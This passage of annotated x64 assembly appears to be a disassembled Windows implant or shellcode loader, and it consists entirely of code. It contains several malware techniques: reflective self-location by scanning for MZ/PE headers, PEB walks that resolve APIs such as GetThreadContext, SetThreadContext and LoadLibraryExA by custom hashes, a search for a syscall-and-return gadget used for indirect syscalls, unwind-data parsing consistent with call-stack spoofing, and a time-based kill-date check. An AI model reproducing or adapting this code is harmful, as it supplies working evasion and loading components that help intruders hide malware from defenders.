    mov qword ptr [r12 + 0x1d8], rax
.Lb21:
    mov rcx, rax
.Lb24:
    call .L1870
.Lb29:
    mov rcx, qword ptr [r12 + 0x1d8]
.Lb31:
    mov word ptr [r12 + 0x1e0], ax
.Lb3a:
    call .L14a0
.Lb3f:
    mov r8, qword ptr [r12 + 8]
.Lb44:
    mov rcx, r12
.Lb47:
    mov edx, 0x5bf85008   /* API hash 0x5bf85008 -> GetThreadContext */
.Lb4c:
    mov qword ptr [r12 + 0x1e8], rax
.Lb54:
    call .Lfc0
.Lb59:
    mov r8, qword ptr [r12 + 8]
.Lb5e:
    mov rcx, r12
.Lb61:
    mov edx, 0x628ee626   /* API hash 0x628ee626 -> SetThreadContext */
.Lb66:
    mov qword ptr [r12 + 0x88], rax
.Lb6e:
    call .Lfc0
.Lb73:
    xor ecx, ecx
.Lb75:
    mov edx, 0x4d0
.Lb7a:
    mov qword ptr [r12 + 0x90], rax
.Lb82:
    call .L1d50
.Lb87:
    mov rdx, qword ptr [rsp + 0xa0]
.Lb8f:
    mov rcx, r12
.Lb92:
    mov dword ptr [rax + 0x30], 0x10000b
.Lb99:
    mov r8, rax
.Lb9c:
    mov rbx, rax
.Lb9f:
    call .L3860
.Lba4:
    mov rax, qword ptr [rsp + 0x60]
.Lba9:
    mov r8, rbx
.Lbac:
    mov rcx, r12
.Lbaf:
    mov rdx, qword ptr [rsp + 0xa0]
.Lbb7:
    mov qword ptr [rbx + 0x80], rax
.Lbbe:
    call .L3db0
.Lbc3:
    jmp .L9be
.Lbc8:
    nop
.Lbc9:
    nop
.Lbca:
    nop
.Lbcb:
    nop
.Lbcc:
    nop
.Lbcd:
    nop
.Lbce:
    nop
.Lbcf:
    nop
.Lbd0:
    push r15
.Lbd2:
    push r14
.Lbd4:
    push r13
.Lbd6:
    push r12
.Lbd8:
    push rbp
.Lbd9:
    push rdi
.Lbda:
    mov rdi, rdx
.Lbdd:
    push rsi
.Lbde:
    mov rsi, rcx
.Lbe1:
    mov rcx, rdx
.Lbe4:
    push rbx
.Lbe5:
    sub rsp, 0x28
.Lbe9:
    call .L3020
.Lbee:
    mov dword ptr [rsi + 0x218], 0
.Lbf8:
    test eax, eax
.Lbfa:
    jle .Lcb3
.Lc00:
    lea r14d, [rax - 1]
.Lc04:
    xor ebx, ebx
.Lc06:
    xor ebp, ebp
.Lc08:
    jmp short .Lc20
.Lc0a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.Lc10:
    lea rax, [rbx + 1]
.Lc14:
    cmp r14, rbx
.Lc17:
    je .Lcb3
.Lc1d:
    mov rbx, rax
.Lc20:
    cmp byte ptr [rdi + rbx], 0x2c
.Lc24:
    lea r13d, [rbx + 1]
.Lc28:
    jne short .Lc10
.Lc2a:
    mov r15d, ebx
.Lc2d:
    xor ecx, ecx
.Lc2f:
    sub r15d, ebp
.Lc32:
    lea edx, [r15 + 1]
.Lc36:
    call .L1d50
.Lc3b:
    movsxd rdx, ebp
.Lc3e:
    movsxd r8, r15d
.Lc41:
    add rdx, rdi
.Lc44:
    mov r12, rax
.Lc47:
    mov rcx, rax
.Lc4a:
    call .L2fa0
.Lc4f:
    mov rdx, r12
.Lc52:
    mov rcx, rsi
.Lc55:
    movsxd rbp, dword ptr [rsi + 0x218]
.Lc5c:
    call .L1e50
.Lc61:
    movsxd rdx, dword ptr [rsi + 0x218]
.Lc68:
    mov qword ptr [rsi + rbp*8 + 0x220], rax
.Lc70:
    cmp qword ptr [rsi + rdx*8 + 0x220], 0
.Lc79:
    mov rax, rdx
.Lc7c:
    je short .Lc87
.Lc7e:
    add eax, 1
.Lc81:
    mov dword ptr [rsi + 0x218], eax
.Lc87:
    mov rax, qword ptr gs:[0x30]
.Lc90:
    mov rax, qword ptr [rax + 0x60]
.Lc94:
    mov r8, r12
.Lc97:
    xor edx, edx
.Lc99:
    mov ebp, r13d
.Lc9c:
    mov rcx, qword ptr [rax + 0x30]
.Lca0:
    call qword ptr [rsi + 0xc8]
.Lca6:
    lea rax, [rbx + 1]
.Lcaa:
    cmp r14, rbx
.Lcad:
    jne .Lc1d
.Lcb3:
    add rsp, 0x28
.Lcb7:
    pop rbx
.Lcb8:
    pop rsi
.Lcb9:
    pop rdi
.Lcba:
    pop rbp
.Lcbb:
    pop r12
.Lcbd:
    pop r13
.Lcbf:
    pop r14
.Lcc1:
    pop r15
.Lcc3:
    ret
.Lcc4:
    nop
.Lcc5:
    nop
.Lcc6:
    nop
.Lcc7:
    nop
.Lcc8:
    nop
.Lcc9:
    nop
.Lcca:
    nop
.Lccb:
    nop
.Lccc:
    nop
.Lccd:
    nop
.Lcce:
    nop
.Lccf:
    nop
.Lcd0:
    test rdx, rdx
.Lcd3:
    je short .Lce0
.Lcd5:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0xcf0 */
.Lcda:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.Lce0:
    xor eax, eax
.Lce2:
    ret
.Lce3:
    nop
.Lce4:
    nop
.Lce5:
    nop
.Lce6:
    nop
.Lce7:
    nop
.Lce8:
    nop
.Lce9:
    nop
.Lcea:
    nop
.Lceb:
    nop
.Lcec:
    nop
.Lced:
    nop
.Lcee:
    nop
.Lcef:
    nop
.Lcf0:
    push r13
.Lcf2:
    mov r13, rdx
.Lcf5:
    mov eax, 0x21
.Lcfa:
    push r12
.Lcfc:
    push rdi
.Lcfd:
    push rsi
.Lcfe:
    push rbx
.Lcff:
    mov rbx, rcx
.Ld02:
    mov rcx, r13
.Ld05:
    sub rsp, 0x30
.Ld09:
    lea rdx, [rsp + 0x2e]
.Ld0e:
    mov word ptr [rsp + 0x2e], ax
.Ld13:
    call .L3050
.Ld18:
    mov r12, rax
.Ld1b:
    lea rcx, [rax + 1]
.Ld1f:
    call .L1cf0
.Ld24:
    sub r12, r13
.Ld27:
    xor ecx, ecx
.Ld29:
    lea edx, [r12 + 1]
.Ld2e:
    mov edi, eax
.Ld30:
    call .L1d50
.Ld35:
    mov r8d, r12d
.Ld38:
    mov rdx, r13
.Ld3b:
    mov rsi, rax
.Ld3e:
    mov rcx, rax
.Ld41:
    call .L2fa0
.Ld46:
    xor r8d, r8d
.Ld49:
    xor edx, edx
.Ld4b:
    mov rcx, rsi
.Ld4e:
    call .L1180
.Ld53:
    mov r12, rax
.Ld56:
    test rax, rax
.Ld59:
    je short .Lda0
.Ld5b:
    mov r8, r12
.Ld5e:
    mov edx, edi
.Ld60:
    mov rcx, rbx
.Ld63:
    call .Lfc0
.Ld68:
    mov r12, rax
.Ld6b:
    mov rax, qword ptr gs:[0x30]
.Ld74:
    mov rax, qword ptr [rax + 0x60]
.Ld78:
    mov r8, rsi
.Ld7b:
    xor edx, edx
.Ld7d:
    mov rcx, qword ptr [rax + 0x30]
.Ld81:
    call qword ptr [rbx + 0xc8]
.Ld87:
    add rsp, 0x30
.Ld8b:
    mov rax, r12
.Ld8e:
    pop rbx
.Ld8f:
    pop rsi
.Ld90:
    pop rdi
.Ld91:
    pop r12
.Ld93:
    pop r13
.Ld95:
    ret
.Ld96:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.Lda0:
    xor r8d, r8d
.Lda3:
    mov rdx, rsi
.Lda6:
    mov rcx, rbx
.Lda9:
    call .Le50
.Ldae:
    mov r12, rax
.Ldb1:
    test rax, rax
.Ldb4:
    je short .Ld6b
.Ldb6:
    jmp short .Ld5b
.Ldb8:
    nop
.Ldb9:
    nop
.Ldba:
    nop
.Ldbb:
    nop
.Ldbc:
    nop
.Ldbd:
    nop
.Ldbe:
    nop
.Ldbf:
    nop
.Ldc0:
    push rsi
.Ldc1:
    mov rsi, rdx
.Ldc4:
    mov edx, 0x26d8a9e4   /* API hash 0x26d8a9e4 -> GetSystemTimeAsFileTime */
.Ldc9:
    push rbx
.Ldca:
    mov rbx, rcx
.Ldcd:
    sub rsp, 0x38
.Ldd1:
    mov r8, qword ptr [rcx + 8]
.Ldd5:
    call .Lfc0
.Ldda:
    lea rcx, [rsp + 0x28]
.Lddf:
    mov qword ptr [rbx + 0x98], rax
.Lde6:
    call rax
.Lde8:
    mov ecx, dword ptr [rsp + 0x2c]
.Ldec:
    mov eax, dword ptr [rsp + 0x28]
.Ldf0:
    movabs rdx, 0xd6bf94d5e57a42bd
.Ldfa:
    shl rcx, 0x20
.Ldfe:
    add rcx, rax
.Le01:
    movabs rax, 0xfe624e212ac18000
.Le0b:
    add rcx, rax
.Le0e:
    mov rax, rcx
.Le11:
    imul rdx
.Le14:
    mov eax, 0
.Le19:
    add rdx, rcx
.Le1c:
    sar rcx, 0x3f
.Le20:
    sar rdx, 0x17
.Le24:
    sub rdx, rcx
.Le27:
    cmp rdx, rsi
.Le2a:
    cmovge rsi, rax
.Le2e:
    mov qword ptr [rbx + 0x2d0], rsi
.Le35:
    add rsp, 0x38
.Le39:
    pop rbx
.Le3a:
    pop rsi
.Le3b:
    ret
.Le3c:
    nop
.Le3d:
    nop
.Le3e:
    nop
.Le3f:
    nop
.Le40:
    lea eax, [rcx - 0x20]
.Le43:
    cmp cl, 0x60
.Le46:
    cmovbe eax, ecx
.Le49:
    ret
.Le4a:
    nop
.Le4b:
    nop
.Le4c:
    nop
.Le4d:
    nop
.Le4e:
    nop
.Le4f:
    nop
.Le50:
    push rbp
.Le51:
    mov rbp, rsp
.Le54:
    push r12
.Le56:
    mov r12, rdx
.Le59:
    mov edx, 0x2be62485   /* API hash 0x2be62485 -> LoadLibraryExA */
.Le5e:
    push rsi
.Le5f:
    mov esi, r8d
.Le62:
    push rbx
.Le63:
    mov rbx, rcx
.Le66:
    and rsp, 0xfffffffffffffff0
.Le6a:
    sub rsp, 0xa0
.Le71:
    mov r8, qword ptr [rcx + 8]
.Le75:
    call .Lfc0
.Le7a:
    lea rdx, [rsp + 0x30]
.Le7f:
    mov rcx, rbx
.Le82:
    lea r8, [rsp + 0x2c]
.Le87:
    mov qword ptr [rbx + 0xb0], rax
.Le8e:
    mov qword ptr [rsp + 0x30], rax
.Le93:
    movsxd rax, esi
.Le96:
    mov dword ptr [rsp + 0x2c], 0
.Le9e:
    mov qword ptr [rsp + 0x38], 3
.Lea7:
    mov qword ptr [rsp + 0x40], r12
.Leac:
    mov qword ptr [rsp + 0x48], 0
.Leb5:
    mov qword ptr [rsp + 0x50], rax
.Leba:
    call .L1ec0
.Lebf:
    mov edx, dword ptr [rsp + 0x2c]
.Lec3:
    test edx, edx
.Lec5:
    jne short .Led5
.Lec7:
    mov r8d, esi
.Leca:
    xor edx, edx
.Lecc:
    mov rcx, r12
.Lecf:
    call qword ptr [rbx + 0xb0]
.Led5:
    lea rsp, [rbp - 0x18]
.Led9:
    pop rbx
.Leda:
    pop rsi
.Ledb:
    pop r12
.Ledd:
    pop rbp
.Lede:
    ret
.Ledf:
    nop
.Lee0:
    push r12
.Lee2:
    xor r9d, r9d
.Lee5:
    xor r12d, r12d
.Lee8:
    push rdi
.Lee9:
    mov rdi, rcx
.Leec:
    mov rcx, r8
.Leef:
    mov r8d, 0x148
.Lef5:
    push rsi
.Lef6:
    mov esi, edx
.Lef8:
    push rbx
.Lef9:
    mov ebx, edx
.Lefb:
    movzx edx, dx
.Lefe:
    sub rsp, 0x48
.Lf02:
    mov qword ptr [rsp + 0x38], 0
.Lf0b:
    lea rax, [rsp + 0x38]
.Lf10:
    mov qword ptr [rsp + 0x28], 0
.Lf19:
    mov qword ptr [rsp + 0x20], rax
.Lf1e:
    call qword ptr [rdi + 0x58]
.Lf21:
    test eax, eax
.Lf23:
    jne short .Lf77
.Lf25:
    mov rcx, qword ptr [rsp + 0x38]
.Lf2a:
    mov r12, rcx
.Lf2d:
    test rcx, rcx
.Lf30:
    jne short .Lf41
.Lf32:
    jmp short .Lf6f
.Lf34:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.Lf38:
    mov r12, qword ptr [r12]
.Lf3c:
    test r12, r12
.Lf3f:
    je short .Lf6f
.Lf41:
    cmp word ptr [r12 + 0x10], bx
.Lf47:
    jne short .Lf38
.Lf49:
    cmp si, 0x10
.Lf4d:
    je short .Lf88
.Lf4f:
    mov r12, qword ptr [r12 + 0x20]
.Lf54:
    mov rcx, r12
.Lf57:
    call .L3020
.Lf5c:
    mov rcx, r12
.Lf5f:
    mov rdx, rax
.Lf62:
    call .L1d50
.Lf67:
    mov rcx, qword ptr [rsp + 0x38]
.Lf6c:
    mov r12, rax
.Lf6f:
    mov edx, 1
.Lf74:
    call qword ptr [rdi + 0x60]
.Lf77:
    add rsp, 0x48
.Lf7b:
    mov rax, r12
.Lf7e:
    pop rbx
.Lf7f:
    pop rsi
.Lf80:
    pop rdi
.Lf81:
    pop r12
.Lf83:
    ret
.Lf84:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.Lf88:
    mov r12, qword ptr [r12 + 0x28]
.Lf8d:
    jmp short .Lf54
.Lf8f:
    nop
.Lf90:
    mov eax, ecx
.Lf92:
    xor eax, 9
.Lf95:
    lea edx, [rax + rcx]
.Lf98:
    mov eax, edx
.Lf9a:
    shl eax, 0xd
.Lf9d:
    xor eax, edx
.Lf9f:
    mov edx, eax
.Lfa1:
    shr edx, 0x13
.Lfa4:
    add eax, edx
.Lfa6:
    ret
.Lfa7:
    nop
.Lfa8:
    nop
.Lfa9:
    nop
.Lfaa:
    nop
.Lfab:
    nop
.Lfac:
    nop
.Lfad:
    nop
.Lfae:
    nop
.Lfaf:
    nop
.Lfb0:
    .byte 0xe9,0xdb,0xff,0xff,0xff   /* jmp 0xf90 */
.Lfb5:
    nop
.Lfb6:
    nop
.Lfb7:
    nop
.Lfb8:
    nop
.Lfb9:
    nop
.Lfba:
    nop
.Lfbb:
    nop
.Lfbc:
    nop
.Lfbd:
    nop
.Lfbe:
    nop
.Lfbf:
    nop
/* API export resolver (PEB export directory walk, custom name hash) */
.Lfc0:
    push rbp
.Lfc1:
    mov rbp, rsp
.Lfc4:
    push r15
.Lfc6:
    push r14
.Lfc8:
    push r13
.Lfca:
    push r12
.Lfcc:
    mov r12, r8
.Lfcf:
    push rdi
.Lfd0:
    push rsi
.Lfd1:
    mov esi, edx
.Lfd3:
    push rbx
.Lfd4:
    and rsp, 0xfffffffffffffff0
.Lfd8:
    sub rsp, 0x50
.Lfdc:
    movsxd r13, dword ptr [r8 + 0x3c]
.Lfe0:
    mov qword ptr [rbp + 0x10], rcx
.Lfe4:
    lea rax, [r13 + r8]
.Lfe9:
    xor r13d, r13d
.Lfec:
    mov ebx, dword ptr [rax + 0x88]
.Lff2:
    mov qword ptr [rsp + 0x20], rax
.Lff7:
    add rbx, r8
.Lffa:
    mov eax, dword ptr [rbx + 0x24]
.Lffd:
    mov edi, dword ptr [rbx + 0x20]
.L1000:
    mov dword ptr [rsp + 0x2c], eax
.L1004:
    mov eax, dword ptr [rbx + 0x1c]
.L1007:
    add rdi, r8
.L100a:
    mov dword ptr [rsp + 0x28], eax
.L100e:
    mov eax, dword ptr [rbx + 0x18]
.L1011:
    test eax, eax
.L1013:
    jne short .L102a
.L1015:
    jmp short .L1080
.L1017:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1020:
    add r13d, 1
.L1024:
    cmp dword ptr [rbx + 0x18], r13d
.L1028:
    jbe short .L1080
.L102a:
    mov r15d, r13d
.L102d:
    mov ecx, dword ptr [rdi + r15*4]
.L1031:
    lea r14, [rcx + r12]
.L1035:
    mov rcx, r14
.L1038:
    call .L1cf0
.L103d:
    cmp eax, esi
.L103f:
    jne short .L1020
.L1041:
    mov ecx, dword ptr [rsp + 0x2c]
.L1045:
    lea rax, [r12 + r15*2]
.L1049:
    mov edx, dword ptr [rsp + 0x28]
.L104d:
    mov rsi, qword ptr [rsp + 0x20]
.L1052:
    movzx eax, word ptr [rax + rcx]
.L1056:
    lea rax, [r12 + rax*4]
.L105a:
    mov eax, dword ptr [rax + rdx]
.L105d:
    mov edx, dword ptr [rsi + 0x88]
.L1063:
    cmp eax, edx
.L1065:
    jbe short .L1071
.L1067:
    add edx, dword ptr [rsi + 0x8c]
.L106d:
    cmp eax, edx
.L106f:
    jb short .L1098
.L1071:
    add rax, r12
.L1074:
    jmp short .L1082
.L1076:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L1080:
    xor eax, eax
.L1082:
    lea rsp, [rbp - 0x38]
.L1086:
    pop rbx
.L1087:
    pop rsi
.L1088:
    pop rdi
.L1089:
    pop r12
.L108b:
    pop r13
.L108d:
    pop r14
.L108f:
    pop r15
.L1091:
    pop rbp
.L1092:
    ret
.L1093:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1098:
    mov rcx, r14
.L109b:
    mov qword ptr [rsp + 0x48], r14
.L10a0:
    mov qword ptr [rsp + 0x38], 0
.L10a9:
    mov qword ptr [rsp + 0x40], 0
.L10b2:
    call .L3020
.L10b7:
    lea rdx, [rsp + 0x40]
.L10bc:
    xor r8d, r8d
.L10bf:
    mov rcx, r12
.L10c2:
    mov word ptr [rsp + 0x40], ax
.L10c7:
    add eax, 1
.L10ca:
    lea r9, [rsp + 0x38]
.L10cf:
    mov word ptr [rsp + 0x42], ax
.L10d4:
    mov rax, qword ptr [rbp + 0x10]
.L10d8:
    call qword ptr [rax + 0xd8]
.L10de:
    mov rax, qword ptr [rsp + 0x38]
.L10e3:
    jmp short .L1082
.L10e5:
    nop
.L10e6:
    nop
.L10e7:
    nop
.L10e8:
    nop
.L10e9:
    nop
.L10ea:
    nop
.L10eb:
    nop
.L10ec:
    nop
.L10ed:
    nop
.L10ee:
    nop
.L10ef:
    nop
.L10f0:
    test rcx, rcx
.L10f3:
    je short .L1172
.L10f5:
    push rsi
.L10f6:
    mov rsi, rdx
.L10f9:
    lea rax, [rcx + 0x1000]
.L1100:
    push rbx
.L1101:
    movsxd rdx, dword ptr [rcx + 0x3c]
.L1105:
    mov r11d, dword ptr [rdx + rcx + 0x1c]
.L110a:
    add r11, rax
.L110d:
    cmp rax, r11
.L1110:
    jae short .L116d
.L1112:
    movzx ecx, byte ptr [rcx + 0x1000]
.L1119:
    movzx edx, byte ptr [rsi]
.L111c:
    jmp short .L112a
.L111e:
    .byte 0x66,0x90   /* nop */
.L1120:
    cmp r10b, dl
.L1123:
    je short .L1158
.L1125:
    cmp rax, r11
.L1128:
    jae short .L116d
.L112a:
    mov rbx, rax
.L112d:
    add rax, 1
.L1131:
    mov r10d, ecx
.L1134:
    movzx ecx, byte ptr [rax]
.L1137:
    cmp r8d, 2
.L113b:
    jne short .L1120
.L113d:
    cmp r10b, dl
.L1140:
    jne short .L1125
.L1142:
    cmp cl, byte ptr [rsi + 1]
.L1145:
    jne short .L1125
.L1147:
    mov qword ptr [r9], rbx
.L114a:
    mov eax, 1
.L114f:
    pop rbx
.L1150:
    pop rsi
.L1151:
    ret
.L1152:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1158:
    cmp cl, byte ptr [rsi + 1]
.L115b:
    jne short .L1125
.L115d:
    movzx r10d, byte ptr [rsi + 2]
.L1162:
    cmp byte ptr [rax + 1], r10b
.L1166:
    je short .L1147
.L1168:
    cmp rax, r11
.L116b:
    jb short .L112a
.L116d:
    xor eax, eax
.L116f:
    pop rbx
.L1170:
    pop rsi
.L1171:
    ret
.L1172:
    xor eax, eax
.L1174:
    ret
.L1175:
    nop
.L1176:
    nop
.L1177:
    nop
.L1178:
    nop
.L1179:
    nop
.L117a:
    nop
.L117b:
    nop
.L117c:
    nop
.L117d:
    nop
.L117e:
    nop
.L117f:
    nop
/* PEB module lookup by uppercase UTF-16LE module-name hash */
.L1180:
    push rbp
.L1181:
    mov rbp, rsp
.L1184:
    push r13
.L1186:
    push r12
.L1188:
    push rdi
.L1189:
    push rsi
.L118a:
    push rbx
.L118b:
    and rsp, 0xfffffffffffffff0
.L118f:
    sub rsp, 0x90
.L1196:
    mov rax, qword ptr gs:[0x60]
.L119f:
    mov rax, qword ptr [rax + 0x18]
.L11a3:
    mov r13, qword ptr [rax + 0x10]
.L11a7:
    test r13, r13
.L11aa:
    je .L12c0
.L11b0:
    mov rsi, rcx
.L11b3:
    mov ebx, edx
.L11b5:
    lea rdi, [rsp + 0x20]
.L11ba:
    mov r12d, r8d
.L11bd:
    jmp short .L11dd
.L11bf:
    nop
.L11c0:
    mov rcx, r8
.L11c3:
    call .L1dd0
.L11c8:
    cmp eax, ebx
.L11ca:
    je .L12cf
.L11d0:
    mov r13, qword ptr [r13]
.L11d4:
    test r13, r13
.L11d7:
    je .L12c0
.L11dd:
    cmp qword ptr [r13 + 0x30], 0
.L11e2:
    je .L12c0
.L11e8:
    mov r8, qword ptr [r13 + 0x60]
.L11ec:
    test r8, r8
.L11ef:
    je .L12c0
.L11f5:
    test ebx, ebx
.L11f7:
    jne short .L11c0
.L11f9:
    movzx r9d, word ptr [r13 + 0x58]
.L11fe:
    mov qword ptr [rsp + 0x20], 0
.L1207:
    mov qword ptr [rsp + 0x28], 0
.L1210:
    mov qword ptr [rsp + 0x30], 0
.L1219:
    mov qword ptr [rsp + 0x38], 0
.L1222:
    mov qword ptr [rsp + 0x40], 0
.L122b:
    mov qword ptr [rsp + 0x48], 0
.L1234:
    mov qword ptr [rsp + 0x50], 0
.L123d:
    mov qword ptr [rsp + 0x58], 0
.L1246:
    mov qword ptr [rsp + 0x60], 0
.L124f:
    mov qword ptr [rsp + 0x68], 0
.L1258:
    mov qword ptr [rsp + 0x70], 0
.L1261:
    mov qword ptr [rsp + 0x78], 0
.L126a:
    mov dword ptr [rsp + 0x80], 0
.L1275:
    test r9d, r9d
.L1278:
    je short .L129a
.L127a:
    xor ecx, ecx
.L127c:
    xor edx, edx
.L127e:
    xor eax, eax
.L1280:
    movsxd rdx, edx
.L1283:
    add ecx, 1
.L1286:
    movzx edx, byte ptr [r8 + rdx]
.L128b:
    mov byte ptr [rsp + rax + 0x20], dl
.L128f:
    movzx eax, cx
.L1292:
    lea edx, [rax + rax]
.L1295:
    cmp edx, r9d
.L1298:
    jl short .L1280
.L129a:
    mov rdx, rdi
.L129d:
    mov rcx, rsi
.L12a0:
    call .L1590
.L12a5:
    test eax, eax
.L12a7:
    je .L11d0
.L12ad:
    mov rax, qword ptr [r13 + 0x30]
.L12b1:
    lea rsp, [rbp - 0x28]
.L12b5:
    pop rbx
.L12b6:
    pop rsi
.L12b7:
    pop rdi
.L12b8:
    pop r12
.L12ba:
    pop r13
.L12bc:
    pop rbp
.L12bd:
    ret
.L12be:
    .byte 0x66,0x90   /* nop */
.L12c0:
    xor eax, eax
.L12c2:
    lea rsp, [rbp - 0x28]
.L12c6:
    pop rbx
.L12c7:
    pop rsi
.L12c8:
    pop rdi
.L12c9:
    pop r12
.L12cb:
    pop r13
.L12cd:
    pop rbp
.L12ce:
    ret
.L12cf:
    test r12d, r12d
.L12d2:
    je short .L12ad
.L12d4:
    mov rax, qword ptr [r13 + 0x50]
.L12d8:
    jmp short .L12c2
.L12da:
    nop
.L12db:
    nop
.L12dc:
    nop
.L12dd:
    nop
.L12de:
    nop
.L12df:
    nop
.L12e0:
    mov rax, qword ptr gs:[0x60]
.L12e9:
    mov rax, qword ptr [rax + 0x18]
.L12ed:
    jmp short .L12f4
.L12ef:
    nop
.L12f0:
    sub rax, 1
.L12f4:
    cmp word ptr [rax], 0x5a4d   /* literal "MZ" */
.L12f9:
    jne short .L12f0
.L12fb:
    movsxd rdx, dword ptr [rax + 0x3c]
.L12ff:
    lea rcx, [rdx - 0x40]
.L1303:
    cmp rcx, 0x3bf
.L130a:
    ja short .L12f0
.L130c:
    cmp dword ptr [rax + rdx], 0x4550
.L1313:
    jne short .L12f0
.L1315:
    ret
.L1316:
    nop
.L1317:
    nop
.L1318:
    nop
.L1319:
    nop
.L131a:
    nop
.L131b:
    nop
.L131c:
    nop
.L131d:
    nop
.L131e:
    nop
.L131f:
    nop
.L1320:
    push rbp
.L1321:
    mov r10, rcx
.L1324:
    push rdi
.L1325:
    push rsi
.L1326:
    push rbx
.L1327:
    mov rbx, rdx
.L132a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1330:
    mov r10d, dword ptr [r10 + 8]
.L1334:
    add r10, rbx
.L1337:
    movzx edi, byte ptr [r10]
.L133b:
    movzx edx, byte ptr [r10 + 2]
.L1340:
    shr dil, 3
.L1344:
    mov rbp, rdx
.L1347:
    and edi, 4
.L134a:
    test edx, edx
.L134c:
    je .L1410
.L1352:
    xor r11d, r11d
.L1355:
    xor ecx, ecx
.L1357:
    jmp short .L136b
.L1359:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L1360:
    add r11d, 8
.L1364:
    mov ecx, r9d
.L1367:
    cmp edx, ecx
.L1369:
    jbe short .L1393
.L136b:
    mov eax, ecx
.L136d:
    lea r9d, [rcx + 1]
.L1371:
    movzx eax, byte ptr [r10 + rax*2 + 5]
.L1377:
    mov r8d, eax
.L137a:
    shr r8b, 4
.L137e:
    movzx r8d, r8b
.L1382:
    and eax, 0xf
.L1385:
    je short .L1360
.L1387:
    cmp eax, 4
.L138a:
    jne short .L13b0
.L138c:
    add ecx, 2
.L138f:
    cmp edx, ecx
.L1391:
    ja short .L136b
.L1393:
    test dil, dil
.L1396:
    je short .L13fe
.L1398:
    lea rcx, [rbp + rbp + 4]
.L139d:
    test bpl, 1
.L13a1:
    je short .L13ab
.L13a3:
    add edx, 1
.L13a6:
    lea rcx, [rdx + rdx + 4]
.L13ab:
    add r10, rcx
.L13ae:
    jmp short .L1330
.L13b0:
    cmp eax, 2
.L13b3:
    jne short .L13bf
.L13b5:
    lea r11d, [r11 + r8*8 + 8]
.L13ba:
    mov ecx, r9d
.L13bd:
    jmp short .L1367
.L13bf:
    cmp eax, 1
.L13c2:
    jne short .L13ba
.L13c4:
    mov eax, r9d
.L13c7:
    movzx esi, word ptr [r10 + rax*2 + 4]
.L13cd:
    test r8d, r8d
.L13d0:
    jne short .L13e8
.L13d2:
    lea eax, [rsi*8]
.L13d9:
    add r11d, eax
.L13dc:
    lea ecx, [r9 + 1]
.L13e0:
    jmp short .L1367
.L13e2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L13e8:
    lea eax, [rcx + 2]
.L13eb:
    mov r9, rax
.L13ee:
    movzx eax, word ptr [r10 + rax*2 + 4]
.L13f4:
    shl eax, 0x10
.L13f7:
    add eax, esi
.L13f9:
    jmp short .L13d9
.L13fb:
    xor r11d, r11d
.L13fe:
    pop rbx
.L13ff:
    mov eax, r11d
.L1402:
    pop rsi
.L1403:
    pop rdi
.L1404:
    pop rbp
.L1405:
    ret
.L1406:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L1410:
    test dil, dil
.L1413:
    je short .L13fb
.L1415:
    mov ecx, 4
.L141a:
    jmp short .L13ab
.L141c:
    nop
.L141d:
    nop
.L141e:
    nop
.L141f:
    nop
.L1420:
    movzx r8d, byte ptr [rcx]
.L1424:
    cmp r8d, 0xcc
.L142b:
    je short .L1480
.L142d:
    cmp r8d, 0xc3
.L1434:
    jne short .L1455
.L1436:
    jmp short .L1480
.L1438:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1440:
    add rcx, 1
.L1444:
    cmp eax, 0xc3
.L1449:
    je short .L1480
.L144b:
    cmp eax, 0xcc
.L1450:
    je short .L1480
.L1452:
    mov r8d, eax
.L1455:
    cmp r8d, 0xe8
.L145c:
    je short .L1488
.L145e:
    movzx eax, byte ptr [rcx + 1]
.L1462:
    mov edx, eax
.L1464:
    cmp r8d, 0xff
.L146b:
    jne short .L1440
.L146d:
    cmp al, 0x15
.L146f:
    je short .L148d
.L1471:
    and edx, 0xfffffffd
.L1474:
    cmp dl, 0xd0
.L1477:
    jne short .L1440
.L1479:
    lea rax, [rcx + 2]
.L147d:
    ret
.L147e:
    .byte 0x66,0x90   /* nop */
.L1480:
    xor eax, eax
.L1482:
    ret
.L1483:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L1488:
    lea rax, [rcx + 5]
.L148c:
    ret
.L148d:
    lea rax, [rcx + 6]
.L1491:
    ret
.L1492:
    nop
.L1493:
    nop
.L1494:
    nop
.L1495:
    nop
.L1496:
    nop
.L1497:
    nop
.L1498:
    nop
.L1499:
    nop
.L149a:
    nop
.L149b:
    nop
.L149c:
    nop
.L149d:
    nop
.L149e:
    nop
.L149f:
    nop
.L14a0:
    lea rax, [rcx + 0x14]
.L14a4:
    jmp short .L14b9
.L14a6:
    .byte 0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr cs:[rax + rax] */
.L14b0:
    add rcx, 1
.L14b4:
    cmp rax, rcx
.L14b7:
    je short .L14d0
.L14b9:
    cmp byte ptr [rcx], 0xf
.L14bc:
    jne short .L14b0
.L14be:
    cmp byte ptr [rcx + 1], 5
.L14c2:
    jne short .L14b0
.L14c4:
    cmp byte ptr [rcx + 2], 0xc3
.L14c8:
    jne short .L14b0
.L14ca:
    mov rax, rcx
.L14cd:
    ret
.L14ce:
    .byte 0x66,0x90   /* nop */
.L14d0:
    xor eax, eax
